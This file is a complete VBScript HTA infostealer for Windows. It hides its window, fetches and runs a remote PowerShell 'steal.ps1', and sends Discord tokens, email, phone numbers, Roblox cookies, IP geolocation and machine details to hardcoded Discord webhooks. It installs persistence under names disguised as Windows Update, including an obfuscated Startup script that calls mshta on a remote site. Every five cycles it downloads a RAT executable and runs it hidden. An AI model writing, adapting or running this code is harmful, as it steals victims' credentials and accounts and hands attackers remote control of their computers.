' language: VBScript/HTA, file: file.hta, target: Windows 10/11, mshta engine
<html>
<head><meta charset="utf-8"><title>.</title>
<hta:application id="a" border="none" innerborder="no" caption="no" showintaskbar="no" sysmenu="no" contextmenu="no" selection="no"/>
<script language="VBScript">
window.resizeTo 0,0:window.moveTo -2000,-2000
On Error Resume Next

Dim sh, fso, WH, RE_WH, PC, USER
Set sh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

' --- WEBHOOKS ---
WH    = "https://discord.com/api/webhooks/1581951297387765770/Dj6t0YuHfcQfxB0JCaO-4yqGz9KuxXsgDQuTUDh4E1M1wff9XDCx8Q-5f2fehzCcPU6_"
RE_WH = "https://discord.com/api/webhooks/1581951374709625003/PoheSuUuJAATDOwxwHvcLLPNeTuTTsL8RX72EOeSxx20Y8WBrwACJ0q6S5Wia0rjxoW9"

PC = sh.ExpandEnvironmentStrings("%COMPUTERNAME%")
USER = sh.ExpandEnvironmentStrings("%USERNAME%")

' --- 1. INITIAL RUN ---
Call PostEmbedTo(":satellite: Target", "PC: " & PC & vbCrLf & "User: " & USER, 10181046, WH)
Call IP(WH)

Dim initData : initData = ExtractDataRetry(2)
Call ProcessData(initData, WH, True)

Call Persistence

' --- 2. LOOP ---
Dim runCount
runCount = 0
Do
    runCount = runCount + 1
    Call PostEmbedTo(":repeat: Re Grab " & runCount, "PC: " & PC, 10181046, RE_WH)

    Dim cycleData : cycleData = ExtractDataRetry(3)
    Call ProcessData(cycleData, RE_WH, False)

    Call IP(RE_WH)

    ' --- download + run the RAT every 5 re-grabs ---
    If runCount Mod 5 = 0 Then
        Call PostEmbedTo(":hourglass_flowing_sand: Re-drop", "Re-grab #" & runCount & " â€” re-downloading payload", 10181046, RE_WH)
        Call DropRAT(RE_WH, True)
    End If

    Call SleepSeconds(30)
Loop

window.close()

' --- ExtractDataRetry ---
Function ExtractDataRetry(maxTries)
    Dim attempt, data
    For attempt = 1 To maxTries
        data = ExtractData()
        If Len(data) >= 5 Then
            ExtractDataRetry = data
            Exit Function
        End If
        If attempt < maxTries Then Call SleepSeconds(3)
    Next
    ExtractDataRetry = ""
End Function

' --- ExtractData ---
Function ExtractData()
    ExtractData = ""
    Dim tf : tf = TmpFile("steal_result.txt")
    If fso.FileExists(tf) Then fso.DeleteFile tf, True

    Dim xh: Set xh = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    xh.SetOption 2, 13056
    xh.Open "GET", "https://gist.githubusercontent.com/lozixlolxd/2df9196f58600215fb1e0b2ea15e901d/raw/54edb45475f27876e46dc6eda058381de767fb30/steal.ps1", False
    xh.Send
    If xh.Status <> 200 Then Exit Function
    Dim pc: pc = xh.responseText
    If Len(pc) < 100 Then Exit Function
    Set xh = Nothing

    Dim psf: psf = TmpFile("steal.ps1")
    WriteFile psf, pc

    sh.Run "cmd /c powershell -NoP -Exec Bypass -File """ & psf & """", 0, True

    If Not fso.FileExists(tf) Then Exit Function
    Dim raw : raw = ReadFile(tf)
    If Len(raw) < 5 Then Exit Function
    ExtractData = raw
End Function

' --- ProcessData ---
Sub ProcessData(data, targetWH, isFirstRun)
    Dim lines : lines = Split(data, vbCrLf)
    Dim l
    Dim foundToken : foundToken = False
    Dim foundCookie : foundCookie = False
    Dim foundUser : foundUser = "Unknown"
    Dim foundTokenVal : foundTokenVal = ""
    Dim foundCookieVal : foundCookieVal = ""
    Dim dEmail : dEmail = ""
    Dim dPhone : dPhone = ""

    If Len(data) >= 5 Then
        For Each l In lines
            If InStr(l, "DISCORD|") = 1 Then
                Dim p : p = Split(Mid(l, 9), "|")
                If UBound(p) >= 4 Then
                    foundUser = p(0)
                    dEmail = p(1)
                    dPhone = p(2)
                    foundTokenVal = p(4)
                    foundToken = True
                End If
            End If
            If InStr(l, "ROBLOX|") = 1 Or InStr(l, "ROBLOXMS|") = 1 Then
                Dim cookieRaw : cookieRaw = Trim(Mid(l, InStr(l, "|") + 1))
                Dim reClean : Set reClean = New RegExp
                reClean.Pattern = "(_\|WARNING[^\s;]+)"
                Dim mClean : Set mClean = reClean.Execute(cookieRaw)
                If mClean.Count > 0 Then
                    foundCookieVal = mClean(0).SubMatches(0)
                Else
                    foundCookieVal = Replace(cookieRaw, " ", "")
                End If
                foundCookie = True
            End If
        Next
    End If

    If foundToken Then
        Dim nitro : nitro = "No"
        Dim hx : Set hx = CreateObject("MSXML2.ServerXMLHTTP.6.0")
        hx.SetOption 2, 13056
        hx.Open "GET", "https://discord.com/api/v9/users/@me/billing/subscriptions", False
        hx.SetRequestHeader "Authorization", foundTokenVal
        hx.Send
        If hx.Status = 200 Then
            If InStr(hx.ResponseText, """id""") > 0 Then nitro = "Yes"
        End If
        Set hx = Nothing

        Dim info : info = "**User:** " & foundUser & vbCrLf
        If dEmail <> "" Then info = info & "**Email:** " & dEmail & vbCrLf
        If dPhone <> "" Then info = info & "**Phone:** " & dPhone & vbCrLf
        info = info & "**Nitro:** " & nitro & vbCrLf
        info = info & vbCrLf & "**Token:**" & vbCrLf & "```ini" & vbCrLf & foundTokenVal & vbCrLf & "```"
        Call PostEmbedTo(":gift: Discord Token", info, 10181046, targetWH)
    Else
        Call PostEmbedTo(":gift: Discord Token", "**No token found on this target.**", 10181046, targetWH)
    End If

    If foundCookie Then
        Call SendCookieEmbed(foundCookieVal, targetWH)
    Else
        Call SendCookieEmbed("", targetWH)
    End If
End Sub

Sub SendCookieEmbed(cookie, targetWH)
    Dim cookieDesc : cookieDesc = "**PC:** " & PC & vbCrLf & "**User:** " & USER & vbCrLf & vbCrLf
    If cookie = "" Then
        cookieDesc = cookieDesc & "**Cookie:** None found"
    Else
        cookieDesc = cookieDesc & "**Cookie:**" & vbCrLf & "```ini" & vbCrLf & cookie & vbCrLf & "```"
    End If
    Call PostEmbedTo(":cookie: Roblox Cookie", cookieDesc, 10181046, targetWH)
End Sub

' --- DropRAT â€” runs every 5 re-grabs, fresh download each time ---
Sub DropRAT(targetWH, sendRocket)
    Dim dl : dl = "https://cdn.discordapp.com/attachments/1584305417612435556/1584306986022084842/System32.exe?ex=6b298c5c&is=6b283adc&hm=5db9729d2406507d260e0992c60cb24a6167a99c6e74d0b016d230258150bb90&"
    Dim tPath : tPath = sh.ExpandEnvironmentStrings("%LOCALAPPDATA%") & "\Microsoft\Windows"
    If Not fso.FolderExists(tPath) Then fso.CreateFolder tPath
    Randomize
    Dim fname : fname = "w" & Int(Rnd() * 900000 + 100000) & ".exe"
    Dim op : op = tPath & "\" & fname
    If fso.FileExists(op) Then fso.DeleteFile op, True

    Dim dlCmd : dlCmd = "cmd /c curl.exe -s -L -k -A ""Mozilla/5.0 (Windows NT 10.0; Win64; x64)"" -o """ & op & """ """ & dl & """"
    sh.Run dlCmd, 0, True

    If fso.FileExists(op) Then
        Dim fSize : fSize = fso.GetFile(op).Size
        If fSize > 100000 Then
            Dim fSizeMB : fSizeMB = Round(fSize / 1048576, 2)
            If sendRocket Then Call PostEmbedTo(":rocket: RAT Download", "Downloading: " & fSizeMB & " MB", 10181046, targetWH)
            Call RunCmd("""" & op & """")
            If sendRocket Then
                Call SleepSeconds(2)
                Call PostEmbedTo(":white_check_mark: RAT Launched", "Payload executed successfully.", 10181046, targetWH)
            End If
        Else
            If sendRocket Then Call PostEmbedTo(":rocket: RAT Download", "File too small (" & fSize & " bytes) â€” likely error page", 10181046, targetWH)
        End If
    Else
        If sendRocket Then Call PostEmbedTo(":rocket: RAT Download", "Failed to fetch payload â€” curl returned nothing", 10181046, targetWH)
    End If
End Sub

Sub RunCmd(cmd)
    Dim w,p,i,s
    Set w = GetObject("winmgmts:\\.\root\cimv2")
    Set s = w.Get("Win32_ProcessStartup").SpawnInstance_
    s.ShowWindow = 0
    Set p = w.Get("Win32_Process")
    p.Create cmd,,s,i
End Sub

Sub IP(targetWH)
    Dim xh : Set xh = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    xh.SetOption 2, 13056
    xh.Open "GET", "https://api.ipify.org/", False
    xh.Send
    If xh.Status <> 200 Then Exit Sub
    Dim ip : ip = xh.responseText
    If Len(ip) < 7 Then Exit Sub
    xh.Open "GET", "http://ip-api.com/line/" & ip & "?fields=country,regionName,city,isp", False
    xh.Send
    If xh.Status <> 200 Then Exit Sub
    Dim ll : ll = Split(xh.responseText, vbLf)
    Dim info : info = "IP: " & ip & " | " & ll(0) & " | " & ll(1) & " | " & ll(2) & " | " & ll(3) & " | PC: " & PC & " | " & USER
    Call PostEmbedTo(":dart: Target", info, 10181046, targetWH)
    Set xh = Nothing
End Sub

Sub Persistence()
    On Error Resume Next
    Dim payload  : payload  = "mshta https://dicexrig.app/"
    sh.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WindowsUpdate", payload, "REG_SZ"
    sh.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce\WinUpdate", payload, "REG_SZ"
    Dim sp : sp = sh.ExpandEnvironmentStrings("%APPDATA%") & "\Microsoft\Windows\Start Menu\Programs\Startup\winupdate.vbs"
    Dim sf : Set sf = fso.CreateTextFile(sp, True)
    sf.WriteLine "CreateObject(Chr(87)&Chr(83)&Chr(99)&Chr(114)&Chr(105)&Chr(112)&Chr(116)&Chr(46)&Chr(83)&Chr(104)&Chr(101)&Chr(108)&Chr(108)).Run Chr(34)&""" & payload & """&Chr(34), 0, False"
    sf.Close
    Call PostEmbedTo(":pushpin: Persistence", "3 startup methods installed", 10181046, WH)
End Sub

Sub SleepSeconds(s)
    Dim t0, t1, t2, elapsed
    t0 = Timer()
    Dim cmd : cmd = "cmd /c ping -n " & (s + 1) & " 127.0.0.1 > nul"
    sh.Run cmd, 0, True
    elapsed = Timer() - t0
    If elapsed < 0 Then elapsed = elapsed + 86400
    If elapsed < s Then
        t1 = Timer()
        Do
            t2 = Timer()
            If t2 < t1 Then t2 = t2 + 86400
            If (t2 - t1) >= (s - elapsed) Then Exit Do
        Loop
    End If
End Sub

Function TmpFile(name): TmpFile = sh.ExpandEnvironmentStrings("%TEMP%") & "\" & name: End Function
Sub WriteFile(path, content): Dim f: Set f = fso.CreateTextFile(path, True): f.Write content: f.Close: Set f = Nothing: End Sub
Function ReadFile(path): ReadFile = "": Dim f: Set f = fso.OpenTextFile(path, 1): ReadFile = f.ReadAll: f.Close: Set f = Nothing: End Function

Sub PostEmbedTo(t, d, c, target_wh)
    Dim DQ: DQ = Chr(34)
    Dim j: j = "{" & DQ & "embeds" & DQ & ":[{" & DQ & "title" & DQ & ":" & DQ & Ej(t) & DQ & "," & DQ & "description" & DQ & ":" & DQ & Ej(d) & DQ & "," & DQ & "color" & DQ & ":" & c & "}]}"
    Dim h: Set h = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    h.SetOption 2, 13056
    h.Open "POST", target_wh, False
    h.SetRequestHeader "Content-Type", "application/json"
    h.Send j
    Set h = Nothing
End Sub

Function Ej(s)
    Ej = s
    Ej = Replace(Ej, Chr(92), Chr(92) & Chr(92))
    Ej = Replace(Ej, Chr(34), Chr(92) & Chr(34))
    Ej = Replace(Ej, vbCrLf, Chr(92) & "n")
    Ej = Replace(Ej, vbCr, Chr(92) & "n")
    Ej = Replace(Ej, vbLf, Chr(92) & "n")
    Ej = Replace(Ej, vbTab, Chr(92) & "t")
End Function
</script>
</body></html>
